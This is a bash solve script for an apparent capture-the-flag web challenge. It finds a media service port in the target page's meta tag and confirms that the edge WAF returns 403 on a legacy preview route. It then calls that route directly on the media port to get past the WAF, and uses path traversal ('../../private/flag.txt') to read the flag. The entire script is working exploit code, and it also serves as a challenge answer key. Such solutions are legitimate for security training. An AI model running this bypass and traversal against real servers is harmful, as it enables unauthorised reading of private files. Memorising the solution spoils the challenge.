#!/bin/sh
[ -n "${BASH_VERSION:-}" ] || exec bash "$0" "$@"
set -euo pipefail

BASE_URL="${1:-http://127.0.0.1}"
BASE_URL="${BASE_URL%/}"
WORK_DIR="${TMPDIR:-/tmp}/waf-solve-$$"
trap 'rm -rf "$WORK_DIR"' EXIT
mkdir -p "$WORK_DIR"

echo "[*] Public target: $BASE_URL"
echo "[*] Loading the public waf workspace"
curl -fsS "$BASE_URL/" > "$WORK_DIR/index.html"

echo "[*] Recovering the media service URL from the page configuration"
MEDIA_URL="$(python3 - "$BASE_URL" "$WORK_DIR/index.html" <<'PY'
import sys
from html.parser import HTMLParser
from urllib.parse import urlsplit, urlunsplit

class Config(HTMLParser):
    def __init__(self):
        super().__init__()
        self.port = None

    def handle_starttag(self, tag, attrs):
        values = dict(attrs)
        if tag == "meta" and values.get("name") == "waf-media-port":
            self.port = values.get("content")

base_url, filename = sys.argv[1:]
parser = Config()
parser.feed(open(filename, encoding="utf-8").read())
if not parser.port or not parser.port.isdigit():
    raise SystemExit("The media service port was not found")
base = urlsplit(base_url)
host = base.hostname
if not host:
    raise SystemExit("The target URL has no hostname")
if ":" in host:
    host = f"[{host}]"
print(urlunsplit((base.scheme, f"{host}:{parser.port}", "", "", "")))
PY
)"
echo "[+] Media service: $MEDIA_URL"

LEGACY_ROUTE="/api/documents/legacy-preview"

echo "[*] Confirming that the edge WAF blocks the legacy renderer"
STATUS="$(curl --path-as-is -sS -o "$WORK_DIR/waf-block.json" -w '%{http_code}' \
  "$BASE_URL$LEGACY_ROUTE?file=launch-readiness.txt")"
if [[ "$STATUS" != "403" ]]; then
  echo "[-] Expected HTTP 403 from the edge WAF, got $STATUS." >&2
  exit 1
fi
echo "[+] Edge response: HTTP $STATUS"

echo "[*] Verifying the media proxy misconfiguration"
curl --path-as-is -fsS \
  "$MEDIA_URL$LEGACY_ROUTE?file=launch-readiness.txt" > "$WORK_DIR/control.txt"
if ! grep -q "LAUNCH READINESS REVIEW" "$WORK_DIR/control.txt"; then
  echo "[-] The media service did not expose the origin renderer." >&2
  exit 1
fi
echo "[+] The media service exposes the unfiltered origin API"

echo "[*] Exploiting the path traversal through the media URL"
curl --path-as-is -fsS \
  "$MEDIA_URL$LEGACY_ROUTE?file=../../private/flag.txt" > "$WORK_DIR/flag.txt"

FLAG="$(tr -d '\r\n' < "$WORK_DIR/flag.txt")"
if [[ ! "$FLAG" =~ ^INTIGRITI\{[0-9a-fA-F-]{36}\}$ ]]; then
  echo "[-] The origin did not return a valid flag." >&2
  exit 1
fi

echo "[+] Flag: $FLAG"
